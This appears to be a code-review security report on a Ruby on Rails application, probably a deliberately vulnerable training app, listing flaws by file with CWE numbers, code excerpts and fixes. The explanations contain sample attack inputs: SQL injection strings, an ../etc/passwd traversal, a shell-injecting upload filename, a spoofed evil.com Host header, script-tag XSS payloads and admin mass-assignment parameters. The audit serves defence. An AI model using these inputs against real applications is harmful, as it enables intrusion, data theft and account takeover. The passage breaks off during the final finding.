
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
ADD . /myapp
```
- **Explanation**: The image never switches away from the default `root` user, and no `USER` instruction is present. Any process started in the container (web server, background job, or an attacker who achieves code execution through the app) runs with UID 0. This removes the last containment boundary: a container escape or RCE in the Ruby app immediately yields root inside the container, allowing tampering with the filesystem, credential files, and mounted volumes (e.g. Kubernetes service-account tokens) with full privileges. Add a non-root `USER` and use `COPY --chown=` for the application files.

### [MEDIUM] `ADD . /myapp` copies the entire build context, including secrets and VCS metadata
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies every file in the build context into the image layer. Unless a `.dockerignore` exists, this typically includes `.env` files, `config/master.key` / `config/credentials.yml.enc` (and possibly the decryption key), `*.pem`/`*.key` certificates, `.git/` history, and local test fixtures. These secrets are then baked into the image and readable by anyone who can pull it or access the registry, and they persist in intermediate layers even if later deleted. Use explicit `COPY` of only the required paths and enforce a strict `.dockerignore`.

### [LOW] Unpinned system packages and gem tooling
- **File**: `Dockerfile:2,7`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
RUN gem install bundler
```
- **Explanation**: `apt-get install` without version pins resolves to whatever is current at build time, so the same Dockerfile produces different (and potentially compromised or vulnerable) packages over time; the `nodejs` package from Debian's repo is notably old. `gem install bundler` likewise installs the latest Bundler, which may be incompatible with the committed `Gemfile.lock` and can pull in unreviewed versions. Pin exact versions (`build-essential=12.9`, `nodejs=18.19.0+dfsg-6~deb12u2`, `bundler:2.5.11`) and use `bundle install --deployment`/`--frozen` so the lockfile is honored.

### [LOW] apt package lists and caches left in the image
- **File**: `Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The apt lists and downloaded `.deb` archives are retained in the image layer, increasing image size and shipping extra package metadata/attack surface. Combine the update and install in one layer and clean up with `rm -rf /var/lib/apt/lists/* /var/cache/apt/archives/*`.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: The controller explicitly converts the nested `params[:user]` hash to an *unsafe* hash and passes it straight to `update`, bypassing strong parameters. The only filtering removes blank password fields. An attacker who can reach this action can submit `user[admin]=true` (or any other model attribute such as `email`, `role`, `balance`, `confirmed_at`) and have it written directly to the record, granting themselves admin rights or altering arbitrary user attributes. The `to_unsafe_h` call is a deliberate downgrade of Rails' protection and must be replaced with `params.require(:user).permit(...)` with an explicit allow-list.

### [CRITICAL] Authorization check skipped when `admin_id` equals "1"
- **File**: `app/controllers/admin_controller.rb:3, 75-77`
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only applied when `admin_param` is truthy, i.e. when `params[:admin_id] != "1"`. Any request that includes `admin_id=1` therefore bypasses the admin authorization check entirely. Since `admin_id` is attacker-controlled, an unauthenticated/low-privileged user can call `update_user`, `delete_user`, `get_all_users`, `analytics`, etc. with `admin_id=1` and act with full administrative privileges (including deleting arbitrary users via `delete_user`, which only guards against self-deletion). The condition is inverted relative to its intent — it should be `params[:admin_id] == "1"` (or the check should be unconditional).

### [HIGH] Unrestricted user-controlled column list passed to analytics query
- **File**: `app/controllers/admin_controller.rb:10-17, 70-72`
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The set of columns selected in the analytics query is taken verbatim from the keys of the attacker-supplied `field` parameter and interpolated into the query's select list. Unless `Analytics.hits_by_ip` strictly allow-lists these names, an attacker can inject SQL fragments through parameter names (e.g. `field[1) UNION SELECT ...--]=x`), leading to SQL injection and data exfiltration. The field names must be validated against a fixed allow-list of permitted columns before being used to build the query.

### [MEDIUM] Unvalidated IP value used as query filter
- **File**: `app/controllers/admin_controller.rb:16-17`
- **CWE**: CWE-20
- **Evidence**:
```ruby
if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `params[:ip]` is passed unvalidated to the analytics lookup. If the underlying implementation interpolates the value into raw SQL rather than binding it, this is a direct SQL injection vector. The value should be parsed/validated as an IP address (e.g. `IPAddr`/`Resolv` check) and always passed as a bound parameter.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated arbitrary model access via unsafe reflection (`constantize`)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
def show
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.find(params[:id]).to_json
  end
end
```
- **Explanation**: `skip_before_action :authenticated` removes all authentication, and `params[:class]` is passed straight into `classify.constantize`. An attacker fully controls which Ruby constant is resolved (e.g. `class=ActiveRecord::Base`, `class=User`, `class=ActiveStorage::Blob`, `class=ActionController::Base`). Any class whose name is reachable can be resolved and then queried with `.find(params[:id])` / `.all`, dumping arbitrary records — including sensitive tables such as `users` (password digests, tokens), `api_keys`, `sessions`, `ActiveStorage::Attachment` metadata — and, depending on the constant resolved, invoking arbitrary class methods with attacker-controlled arguments. There is no allow-list of permitted models and no authorization check on the resolved model.

### [HIGH] Missing authorization / broken access control on record lookup
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
```
- **Explanation**: Even if the model were restricted, `find(params[:id])` performs an unrestricted primary-key lookup with no ownership or scope check, so any record of that model can be read by guessing/incrementing IDs (IDOR). Combined with the unauthenticated `index` action below, this yields full read access to the data store.

### [HIGH] Unauthenticated bulk data exfiltration via `index`
- **File**: `app/controllers/api/v1/mobile_controller.rb:18`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```ruby
def index
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.all.to_json
  else
    respond_with nil.to_json
  end
end
```
- **Explanation**: `model.all.to_json` serializes every row of the attacker-chosen model with no filtering, pagination, or field restriction, and no authentication. A single request such as `GET /api/v1/mobile?class=user` returns the entire users table (emails, password hashes, tokens, PII) as JSON, enabling mass credential and personal-data theft.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled application-wide
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so Rails' default CSRF token verification is not enabled for any controller inheriting from `ApplicationController`. Any state-changing action (POST/PUT/DELETE) can be triggered cross-site by a malicious page the victim visits while authenticated, since the session cookie is sent automatically and no token is required. This allows attackers to perform actions on behalf of the victim (e.g. changing profile/admin data).

### [HIGH] `sanitize_font` performs no sanitization, enabling stored/reflected XSS
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```ruby
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is exposed as a `helper_method` and is intended to sanitize user-supplied CSS/font names, but it returns the input verbatim. Any value passed through it (e.g. a font name or CSS snippet stored from user input) is rendered unescaped into pages, allowing an attacker to inject `</style><script>...</script>` or `expression()`/`url(javascript:...)` payloads that execute in the context of other users' sessions — leading to session hijacking or account takeover.

### [MEDIUM] Authorization filter does not halt the request chain (broken access control)
- **File**: `app/controllers/application_controller.rb:34`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def administrative
  if !is_admin?
   redirect_to root_url
 end
end
```
- **Explanation**: `redirect_to` does not stop execution in Rails; the action (and any subsequent `before_action`/action code) continues to run after the redirect is issued. Unless the caller adds `and return` or `return if performed?`, a non-admin request still executes the protected action body, so the response may contain the privileged data (double render / data leak) and side effects (state changes) still occur. The same pattern appears in `authenticated` (line 27) and `has_info` (line 51), where the redirect is not followed by `return`.

### [MEDIUM] Host header injection into generated email URLs
- **File**: `app/controllers/application_controller.rb:13`
- **CWE**: CWE-644
- **Evidence**:
```ruby
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: The mailer host is taken directly from the client-supplied `Host` header without validation against an allow-list. An attacker sends a request with `Host: evil.com`; all password-reset/notification emails generated during that request contain links pointing to `evil.com`, so the victim clicks a legitimate-looking email link and lands on the attacker's phishing site (or a token-leaking page), enabling account takeover.

### [MEDIUM] Authentication via unsigned, non-expiring cookie token
- **File**: `app/controllers/application_controller.rb:18`
- **CWE**: CWE-565 / CWE-613
- **Evidence**:
```ruby
def current_user
  @current_user ||= (
    User.find_by(auth_token: cookies[:auth_token].to_s) ||
    User.find_by(id: session[:user_id].to_s)
  )
end
```
- **Explanation**: The `auth_token` cookie is read as a raw, unsigned value and used directly as a bearer credential with no expiry, no rotation and no revocation check. Anyone who obtains the token (via XSS, log leakage, or a shared machine) can authenticate indefinitely. Additionally, `cookies[:auth_token].to_s` converts a missing cookie to `""`, so if any user row has a blank/NULL `auth_token` the lookup can match that account and grant access without valid credentials.

### [LOW] Open redirect through `url` parameter
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: The untrusted `request.fullpath` is embedded as a `url` query parameter in the redirect target. If the login/dashboard code later redirects to `params[:url]`, an attacker can supply an absolute external URL (e.g. `//evil.com`) and get victims redirected to a phishing site after login. The value should be validated to be a relative local path.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe `constantize` on user-supplied parameter enables arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed straight to `constantize`, which resolves any class name loaded in the application (including those from gems, e.g. `Gem::Installer`, `Gem::Requirement`, `ERB`, `ActionView::Template::Handlers::ERB`, `ActiveRecord::Base` subclasses, `Kernel`, `File`, `Dir`, `Net::HTTP`, etc.). The attacker then controls the argument to `.new(path)`. Depending on the class, this allows arbitrary file writes, file reads, command execution, or SSRF (e.g. instantiating classes whose constructors perform network or filesystem operations). The bare `rescue` only swallows the error and redirects, so failed attempts are silent but successful ones are not. This must be replaced with an explicit allow-list mapping of permitted types.

### [HIGH] Path traversal / arbitrary file disclosure in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used as the file path with no sanitization, no `File.basename`, and no confinement to the intended upload directory (`Rails.root.join("public", "data")`). An attacker can request `name=../../../../etc/passwd` (or `..%2f..%2fetc%2fpasswd`) and the controller will `send_file` that path, disclosing arbitrary server files readable by the Rails process (secrets, `config/master.key`, `config/credentials.yml.enc`, `.env`, source code). Combined with the `constantize` issue, the attacker can also select a class whose constructor accepts a path argument.

### [HIGH] Missing authorization check on the `user_id` route parameter (IDOR)
- **File**: `app/controllers/benefit_forms_controller.rb:15,21,64`
- **CWE**: CWE-639
- **Evidence**:
```ruby
redirect_to user_benefit_forms_path(user_id: current_user.id)
...
redirect_to user_benefit_forms_path(user_id: current_user.id)
...
redirect_to user_benefit_forms_path(user_id: current_user.id)
```
- **Explanation**: The controller never verifies that the `user_id` in the route/params belongs to `current_user` (no `authorize`/`before_action` ownership check is visible). Any authenticated user can request another user's benefit forms resource (`/users/:user_id/benefit_forms`) and view or download that user's uploaded documents, since `load_uploaded_files` lists every file in the shared `public/data` directory regardless of owner. This is a horizontal privilege escalation exposing sensitive uploaded personal documents.

### [MEDIUM] Upload validation relies only on client-supplied file extension
- **File**: `app/controllers/benefit_forms_controller.rb:36-45`
- **CWE**: CWE-434
- **Evidence**:
```ruby
allowed_extensions = %w[.pdf .doc .docx .jpg .jpeg .png]
file_extension = File.extname(file.original_filename).downcase

unless allowed_extensions.include?(file_extension)
```
- **Explanation**: The only validation is the extension of the client-supplied `original_filename`; the file's content/MIME type is never inspected. An attacker can upload a file named `shell.pdf` containing HTML/JavaScript or a server-side script. If the file is later served from `public/data` (as `load_uploaded_files` implies) with a content type derived from the extension, this yields stored XSS; if the extension check is bypassed by the storage layer, it can lead to code execution. Content sniffing (magic bytes / `marcel`) and serving uploads from outside the web root with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` are required.

### [LOW] Internal exception details leaked to the user
- **File**: `app/controllers/benefit_forms_controller.rb:60-62`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue => e
  flash[:error] = "Failed to upload file: #{e.message}"
```
- **Explanation**: Raw exception messages (which commonly include absolute file paths, SQL fragments, or class names) are rendered back to the client, aiding reconnaissance for further attacks such as the path traversal and `constantize` issues above.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-supplied data via Marshal.load
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` object is reconstructed directly from an attacker-controlled, Base64-encoded `Marshal` payload. `Marshal.load` on untrusted data is a well-known RCE primitive: a crafted payload can instantiate arbitrary objects and trigger their `marshal_load`/`init_with` hooks (e.g. `Gem::Installer`, `Gem::Requirement`, or Rails gadget chains) leading to remote code execution on the server. The attacker only needs to POST a base64 blob to the reset-password endpoint. Additionally, the deserialized object is then mutated and persisted (`user.save!`), so even non-RCE gadget chains allow arbitrary attribute tampering (e.g. setting `admin`/`role` flags) and account takeover.

### [HIGH] Reflected XSS via html_safe on user-supplied email
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Explanation**: The error message interpolates `params[:email]` and marks the string `html_safe`, so any HTML/JS in the parameter is rendered unescaped in the flash message. An attacker can craft a link such as `.../password_resets/send_forgot_password?email=<script>...</script>` and trick a victim into clicking it, executing script in the application's origin (session theft, credential phishing). Note the success path (line 33) does not use `html_safe`, so this is an inconsistency that reintroduces the classic Rails XSS.

### [HIGH] Weak, guessable password-reset token (unsalted MD5 of email, no expiry, no randomness)
- **File**: `app/controllers/password_resets_controller.rb:47-50, 52-61`
- **CWE**: CWE-330 / CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is fully deterministic: it contains the user id and the MD5 hash of the email address. There is no random nonce, no server-side secret, and no expiry. Anyone who knows (or can guess/brute-force) a user's email can compute the token offline and reset that user's password — a complete account takeover without any interaction from the victim. MD5 is also fast to brute-force for common email patterns. Tokens should be random, single-use, time-limited, and stored hashed server-side.

### [MEDIUM] Unhandled nil dereference / DoS in token validation
- **File**: `app/controllers/password_resets_controller.rb:56-57`
- **CWE**: CWE-476
- **Evidence**:
```ruby
@user = User.find_by(id: $~[:user])
email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: If the numeric id in the token does not correspond to an existing user, `find_by` returns `nil` and `@user.email` raises `NoMethodError`, producing a 500 error. An attacker can enumerate valid ids by observing 200 vs 500 responses, and can trivially trigger unhandled exceptions to pollute logs/monitoring.

### [MEDIUM] Missing password strength / no confirmation of identity before password change
- **File**: `app/controllers/password_resets_controller.rb:8-10`
- **CWE**: CWE-521
- **Evidence**:
```ruby
user.password = params[:password]
user.save!
```
- **Explanation**: The password is set with no minimum length/complexity validation and no check that the requester actually possesses a valid, unexpired reset token — the `params[:user]` object alone is sufficient to change any password. Combined with the deserialization flaw, an attacker can reset any account's password, including administrators.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in pay record deletion
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The `destroy` action looks up the `Pay` record by the attacker-supplied `params[:id]` without scoping the query to the authenticated user (e.g. `current_user.pay`). Any logged-in user can enumerate `id` values and delete other users' direct-deposit/payment records, causing unauthorized data destruction and denial of service for other users' payouts.

### [MEDIUM] Unauthenticated/arbitrary ciphertext decryption oracle endpoint
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-327
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint accepts an arbitrary client-supplied ciphertext and returns its plaintext, with no ownership check that the value belongs to `current_user`. If the encryption uses a static key or a reversible/ECB-style scheme, an attacker can submit ciphertexts obtained elsewhere (or from another user's data) and read back decrypted bank account numbers, exposing sensitive PII. It also acts as a decryption oracle that can be used to confirm/derive plaintext values. The endpoint should verify that the referenced record belongs to the current user before decrypting.

### [LOW] Unhandled exception on invalid direct-deposit input
- **File**: `app/controllers/pay_controller.rb:16`
- **CWE**: CWE-248
- **Evidence**:
```ruby
msg = true if pay.save!
```
- **Explanation**: `save!` raises `ActiveRecord::RecordInvalid` on validation failure (e.g. malformed `bank_account_num`/`bank_routing_num` or out-of-range `percent_of_deposit`). Unless a global `rescue_from` handler exists, the request returns a 500 error with a stack trace in development mode, leaking internal implementation details and enabling trivial error-based information disclosure/DoS of the endpoint.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The post-login destination is taken directly from user-supplied `params[:url]` with no validation that it is a relative path or belongs to an allowed host. An attacker can craft a link such as `https://app.example.com/login?url=https://evil.example.com/phish` (or a protocol-relative `//evil.example.com`). After the victim successfully authenticates, they are silently redirected to the attacker-controlled site, which can impersonate the legitimate login page and harvest credentials/session data (phishing), or serve malware. The same tainted value is also stored in `@url` in `new` (line 7) and typically rendered back into the login form, reinforcing the attack. Fix: only allow local paths, e.g. `redirect_to(params[:url].presence || home_dashboard_index_path)` guarded by a check such as `URI.parse(url).host.nil?` / `url.start_with?('/') && !url.start_with?('//')`, or use `allow_other_host: false` with a validated relative path.

Note: the `rescue RuntimeError => e` block leaves `e` set to `nil` in Ruby, so `flash[:error] = e.message` on line 28 raises `NoMethodError` on failed authentication — a functional bug (error page 500 instead of a friendly message) rather than a security vulnerability.

## app/controllers/tutorials_controller.rb

### [MEDIUM] Regular Expression Denial of Service (ReDoS) via nested quantifiers on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `^(a+)+$` is the canonical catastrophic-backtracking regex. An unauthenticated attacker (the controller skips `authenticated` and `has_info` before_actions) can send `username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` and force the regex engine to explore exponentially many partitions of the `a` run before failing the `$` anchor, consuming a full CPU core for the duration. Rails' `Regexp.timeout` (1s default) only caps the damage per request, but an attacker can issue many concurrent requests to saturate the app's worker pool and cause a denial of service. The same class of issue exists in `redos_email` (line 23) whose pattern contains nested/ambiguous quantifiers (`([a-zA-Z0-9_\-\.]+)@...(([a-zA-Z0-9\-]+\.)+)`) that can also backtrack heavily on long non-matching input. Input length should be bounded before matching, and the regexes should be replaced with linear-time equivalents (as done in `redos_email_safe`).

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into a raw SQL string. An attacker can submit `id = ' OR '1'='1` (or a UNION-based payload) to bypass the WHERE clause and select arbitrary rows, e.g. `id = ' UNION SELECT ...--`. This allows reading/modifying arbitrary user records and potentially extracting database contents via error-based or boolean-based injection. Must use `User.find_by(id: params[:user][:id])` or parameterized queries.

### [CRITICAL] Mass assignment via `permit!` allows privilege escalation
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every attribute, including `admin`, `role`, `password_digest`, `confirmed_at`, etc. During signup (`create`, which is unauthenticated) an attacker can POST `user[admin]=true` and be created as an administrator, or set `password_digest` directly to log in as any account. This is a full account-takeover / privilege-escalation path.

### [HIGH] Insecure Direct Object Reference in account update
- **File**: `app/controllers/users_controller.rb:29-32`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The record to update is chosen by an attacker-supplied `params[:user][:id]` rather than `current_user`. Any authenticated user can modify another user's email, name, and `admin` flag by supplying a different id, and can also change another user's password (lines 33-36) since the password is set on the fetched `user` object. Combined with the permitted `:admin` attribute, this yields full administrative takeover.

### [HIGH] Permitting `admin` attribute on update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` flag is a privilege attribute that should never be mass-assignable from user input. Any user who can reach `update` (including via the IDOR above) can set `admin` to true and gain administrative privileges.

### [MEDIUM] Unhandled exception on `user.save!`
- **File**: `app/controllers/users_controller.rb:36`
- **CWE**: CWE-248
- **Evidence**:
```ruby
message = true if user.save!
```
- **Explanation**: `save!` raises `ActiveRecord::RecordInvalid` on validation failure (e.g. invalid email format or password mismatch). In production this yields a 500 error with a stack trace, disclosing internal implementation details and enabling denial of service of the request; it also skips the intended error handling. Should use `user.save` and check the result.

### [LOW] Password change without verifying current password
- **File**: `app/controllers/users_controller.rb:33-35`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: No current-password verification is required to set a new password. Combined with session hijacking or the IDOR above, an attacker can silently take over an account. Also, the password is compared in plaintext and no strength/length validation is enforced here.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing authorization check allows any user to view another user's work information (IDOR)
- **File**: `app/controllers/work_info_controller.rb:3-9`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-284
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The only validation performed is that the target `params[:user_id]` resolves to an existing, non-admin user. There is no comparison between the target user and the currently authenticated user (`current_user`), nor any policy/ownership check. Any logged-in attacker can simply request `/work_info?user_id=<victim_id>` (or the equivalent route) and the controller will load and render the victim's work information, exposing another user's private records. The `redirect_to` also lacks a `return`, so execution continues after the redirect (double-render / `ActionController::DoubleRenderError`), which can mask the intended error path and lead to inconsistent behavior. Fix: add `return` after `redirect_to` and enforce an ownership/authorization check (e.g. `current_user.id == @user.id` or an explicit policy) before rendering.

## app/models/benefits.rb

### [CRITICAL] Command Injection via unsanitized filename in `system` call
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is fully attacker-controlled (multipart upload `filename` parameter) and is interpolated directly into a shell command string passed to `system` (which invokes `/bin/sh -c` when the argument contains shell metacharacters). A filename such as `a;id>/tmp/pwned;#.txt` results in arbitrary command execution as the web server user. The `silence_streams(STDERR)` wrapper further hides the command output from logs, making the attack stealthy.

### [HIGH] Path Traversal in arbitrary file write (upload filename not sanitized)
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `original_filename` is taken verbatim from the client and may contain `../` sequences (e.g. `../../config/initializers/secret_token.rb`). The file is opened for writing with no path canonicalization or containment check, allowing an attacker to write arbitrary content to any path writable by the Rails process — e.g. overwriting `config/initializers/secret_token.rb` to set a known `secret_key_base`, or dropping a file into `public/` to serve attacker content. Combined with the `cp` command injection above, this yields remote code execution.

### [MEDIUM] Uploaded files stored in web-served `public/` directory
- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: Uploaded content is written verbatim into the `public/` directory, which is served statically by the web server. An attacker can upload HTML/SVG/JS files that are then served from the application's origin, enabling stored XSS against any user visiting the URL (session theft, CSRF-token exfiltration) and potential hosting of malicious content under a trusted domain. No extension allow-list, content-type validation, or randomization of the stored name is performed.

## app/models/user.rb

### [HIGH] Unsalted MD5 used for password hashing
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-916
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
```
```
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as a single unsalted MD5 digest. MD5 is extremely fast to brute force (billions of hashes/sec on a GPU) and rainbow tables for MD5 are freely available; combined with the absence of a per-user salt, identical passwords produce identical hashes and precomputed tables apply to every account. Any database leak (SQLi, backup exposure, insider) yields plaintext passwords for most users. Use a slow, salted KDF such as `bcrypt`, `scrypt`, or `Argon2id` (e.g. `has_secure_password`).

### [HIGH] Authentication token is deterministically derived from the user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The `auth_token` is produced by encrypting the record's own primary key. The value is therefore a deterministic function of a small, sequential, publicly guessable integer (the user id), not a random secret. If the encryption is deterministic (as the name and typical `encrypt_sensitive_value` implementations imply), the token for user id N is identical on every installation and can be precomputed by anyone who can guess ids, or recovered by anyone who learns the encryption key/algorithm. The uniqueness loop only guarantees no two rows share a token, not that it is unguessable. Use `SecureRandom.urlsafe_base64(32)` (or `SecureRandom.hex`) for session/auth tokens.

### [MEDIUM] Login error messages disclose whether an email address exists
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
```
raise "Incorrect Password!"
```
- **Explanation**: Differentiating "email doesn't exist" from "Incorrect Password!" lets an attacker enumerate valid accounts, enabling targeted credential stuffing/phishing. Return a single generic error (e.g. "Invalid email or password") and perform a dummy hash comparison when the user is not found to equalize timing.

### [LOW] Password validation is skipped on update
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-620
- **Evidence**:
```
validates :password, presence: true,
                 confirmation: true,
                 length: {within: 6..40},
                 on: :create,
                 if: :password
```
- **Explanation**: The `on: :create` scope means password strength rules (minimum length, confirmation) are never enforced when the password is changed later, allowing weak or mismatched-confirmation passwords to be set via update endpoints. Apply the validation on update as well (or use `on: :create` plus a separate update-time validation).

## app/models/work_info.rb

### [HIGH] Encryption callback disabled — SSN persisted in plaintext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so `self.SSN` is written to the database column in cleartext on every save. Any SQL injection, backup dump, log capture, or read-only DB access exposes raw SSNs for all users. The `encrypt_ssn` method itself also sets `self.SSN = nil` only when invoked, which never happens.

### [HIGH] Hardcoded global encryption key shared by all records
- **File**: `app/models/work_info.rb:29`
- **CWE**: CWE-321
- **Evidence**:
```
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: A single static `KEY` constant is used for every user's SSN encryption. It is embedded in the source (and thus in the repository/image), so anyone with source access, a leaked repo, or a compromised build host can decrypt every stored SSN. There is no per-record key derivation (no HKDF/PBKDF2), so key rotation or per-subject revocation is impossible and one key compromise decrypts all historical data.

### [MEDIUM] Missing/zero IV produces deterministic, non-randomized ciphertext
- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-329
- **Evidence**:
```
    aes.iv = iv if iv != nil
```
- **Explanation**: When `iv` is nil the IV is never set, so OpenSSL uses the default all-zero IV. In CBC mode with a fixed key and fixed (or zero) IV, identical plaintexts (e.g. the same SSN across users) produce identical ciphertext blocks, enabling equality inference and pattern analysis of the encrypted column. The IV should be randomly generated per encryption and stored alongside the ciphertext.

### [MEDIUM] Unauthenticated encryption (CBC without MAC) allows ciphertext tampering
- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-353
- **Evidence**:
